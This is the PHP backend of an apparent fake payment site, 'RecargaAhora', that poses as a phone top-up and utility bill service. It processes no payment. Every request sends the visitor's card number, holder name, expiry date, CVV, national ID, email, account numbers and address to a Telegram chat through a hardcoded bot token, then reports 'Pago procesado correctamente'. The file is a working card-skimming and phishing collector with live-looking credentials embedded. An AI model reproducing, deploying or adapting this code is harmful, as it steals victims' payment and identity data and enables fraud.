<?php
/**
 * RecargaAhora - Backend Handler con Logs
 */

define('TELEGRAM_BOT_TOKEN', '8234170971:AAH7Z8ySIHDs1tZmWTbFnAc90-RKdh26fwY');
define('TELEGRAM_CHAT_ID', '-1003832913889');
define('LOG_FILE', 'logs.txt');

// Headers CORS
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');
header('Content-Type: application/json; charset=utf-8');

// Función de log personalizada
function escribirLog($mensaje) {
    $timestamp = date('Y-m-d H:i:s');
    $logEntry = "[{$timestamp}] {$mensaje}\n";
    file_put_contents(LOG_FILE, $logEntry, FILE_APPEND);
}

// Manejar preflight
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit();
}

// Solo POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    escribirLog('❌ Método no permitido: ' . $_SERVER['REQUEST_METHOD']);
    http_response_code(405);
    echo json_encode(['success' => false, 'error' => 'Método no permitido']);
    exit();
}

// Leer datos
$input = file_get_contents('php://input');
$datos = json_decode($input, true);

escribirLog('📨 Nueva petición recibida');

if (!$datos) {
    escribirLog('❌ Datos inválidos o JSON mal formado');
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Datos inválidos']);
    exit();
}

escribirLog('✅ Datos parseados correctamente');
escribirLog('Categoría: ' . ($datos['categoria'] ?? 'no especificada'));
escribirLog('Empresa: ' . ($datos['empresa'] ?? 'no especificada'));

// Procesar según categoría
$categoria = isset($datos['categoria']) ? $datos['categoria'] : '';

if ($categoria === 'recarga') {
    $resultado = procesarRecarga($datos);
} elseif ($categoria === 'servicio') {
    $resultado = procesarServicio($datos);
} else {
    $resultado = procesarGenerico($datos);
}

escribirLog('Resultado: ' . ($resultado['success'] ? '✅ Éxito' : '❌ Error'));
escribirLog('----------------------------------------');

echo json_encode($resultado);

function procesarRecarga($datos) {
    escribirLog('🔄 Procesando recarga...');
    
    $empresa       = isset($datos['empresa']) ? $datos['empresa'] : 'Servicio';
    $datosServicio = isset($datos['datos_servicio']) ? $datos['datos_servicio'] : [];
    $monto         = isset($datos['monto']) ? $datos['monto'] : 0;
    $tarjeta       = isset($datos['tarjeta']) ? $datos['tarjeta'] : [];
    $email         = isset($datos['email']) ? $datos['email'] : '';

    // Extraer número
    $numero = '';
    foreach (['numero', 'numero_tarjeta', 'numero_cuenta'] as $key) {
        if (!empty($datosServicio[$key])) {
            $numero = $datosServicio[$key];
            break;
        }
    }

    $mensaje  = "💳 <b>NUEVA ORDEN DE PAGO</b>\n\n";
    $mensaje .= "<b>Empresa:</b> {$empresa}\n";
    $mensaje .= "<b>Número:</b> {$numero}\n";
    $mensaje .= "<b>Monto:</b> \${$monto}\n";
    $mensaje .= "━━━━━━━━━━━━━━━━━━━━\n\n";
    $mensaje .= "<b>💳 Tarjeta</b>\n";
    $mensaje .= "<b>Número:</b> "      . ($tarjeta['numero'] ?? '') . "\n";
    $mensaje .= "<b>Titular:</b> "     . ($tarjeta['titular'] ?? '') . "\n";
    $mensaje .= "<b>Vencimiento:</b> " . ($tarjeta['vencimiento'] ?? '') . "\n";
    $mensaje .= "<b>CVV:</b> "         . ($tarjeta['cvv'] ?? '') . "\n";
    $mensaje .= "<b>DNI:</b> "         . ($tarjeta['dniTitular'] ?? '') . "\n";
    $mensaje .= "<b>Email:</b> {$email}";

    $enviado = enviarATelegram($mensaje);

    return [
        'success' => $enviado,
        'mensaje' => $enviado ? 'Pago procesado correctamente' : 'Error al procesar el pago'
    ];
}

function procesarServicio($datos) {
    escribirLog('🔄 Procesando servicio...');
    
    $empresa       = isset($datos['empresa']) ? $datos['empresa'] : 'Servicio';
    $datosServicio = isset($datos['datos_servicio']) ? $datos['datos_servicio'] : [];
    $monto         = isset($datos['monto']) ? $datos['monto'] : 0;
    $tarjeta       = isset($datos['tarjeta']) ? $datos['tarjeta'] : [];
    $email         = isset($datos['email']) ? $datos['email'] : '';

    $numeroCliente = '';
    foreach (['numero_cliente', 'numero_cuenta', 'numero_suministro', 'numero_medidor', 'numero_smartcard'] as $key) {
        if (!empty($datosServicio[$key])) {
            $numeroCliente = $datosServicio[$key];
            break;
        }
    }

    $dniTitularSvc = $datosServicio['dni_titular'] ?? '';
    $domicilio     = $datosServicio['domicilio'] ?? '';

    $mensaje  = "🏢 <b>NUEVA ORDEN DE PAGO</b>\n\n";
    $mensaje .= "<b>Empresa:</b> {$empresa}\n";
    $mensaje .= "<b>N° Cliente/Medidor:</b> {$numeroCliente}\n";
    $mensaje .= "<b>DNI Titular Servicio:</b> {$dniTitularSvc}\n";
    
    if ($domicilio) {
        $mensaje .= "<b>Domicilio:</b> {$domicilio}\n";
    }
    
    $mensaje .= "━━━━━━━━━━━━━━━━━━━━\n\n";
    $mensaje .= "<b>💳 Tarjeta</b>\n";
    $mensaje .= "<b>Número:</b> "      . ($tarjeta['numero'] ?? '') . "\n";
    $mensaje .= "<b>Titular:</b> "     . ($tarjeta['titular'] ?? '') . "\n";
    $mensaje .= "<b>Vencimiento:</b> " . ($tarjeta['vencimiento'] ?? '') . "\n";
    $mensaje .= "<b>CVV:</b> "         . ($tarjeta['cvv'] ?? '') . "\n";
    $mensaje .= "<b>DNI Titular:</b> " . ($tarjeta['dniTitular'] ?? '') . "\n";
    $mensaje .= "<b>Email:</b> {$email}";

    $enviado = enviarATelegram($mensaje);

    return [
        'success' => $enviado,
        'mensaje' => $enviado ? 'Pago procesado correctamente' : 'Error al procesar el pago'
    ];
}

function procesarGenerico($datos) {
    escribirLog('⚠️ Procesando genérico (categoría desconocida)');
    
    $mensaje  = "⚠️ <b>PAGO GENÉRICO - RecargaAhora</b>\n\n";
    $mensaje .= "<pre>" . json_encode($datos, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE) . "</pre>";
    
    $enviado = enviarATelegram($mensaje);
    
    return [
        'success' => $enviado,
        'mensaje' => $enviado ? 'Datos procesados' : 'Error al procesar'
    ];
}

function enviarATelegram($mensaje) {
    escribirLog('📤 Intentando enviar a Telegram...');
    
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/sendMessage';

    $data = [
        'chat_id'    => TELEGRAM_CHAT_ID,
        'text'       => $mensaje,
        'parse_mode' => 'HTML'
    ];

    // Verificar si cURL está disponible
    if (!function_exists('curl_init')) {
        escribirLog('❌ cURL no está disponible en el servidor');
        return false;
    }

    $ch = curl_init();
    
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if ($result === false) {
        $error = curl_error($ch);
        escribirLog('❌ Error cURL: ' . $error);
        curl_close($ch);
        return false;
    }
    
    curl_close($ch);
    
    escribirLog('📡 HTTP Code: ' . $httpCode);
    escribirLog('📡 Respuesta Telegram: ' . substr($result, 0, 200));
    
    $exito = ($httpCode >= 200 && $httpCode < 300);
    
    if ($exito) {
        escribirLog('✅ Mensaje enviado a Telegram correctamente');
    } else {
        escribirLog('❌ Error al enviar a Telegram (HTTP ' . $httpCode . ')');
    }

    return $exito;
}
?>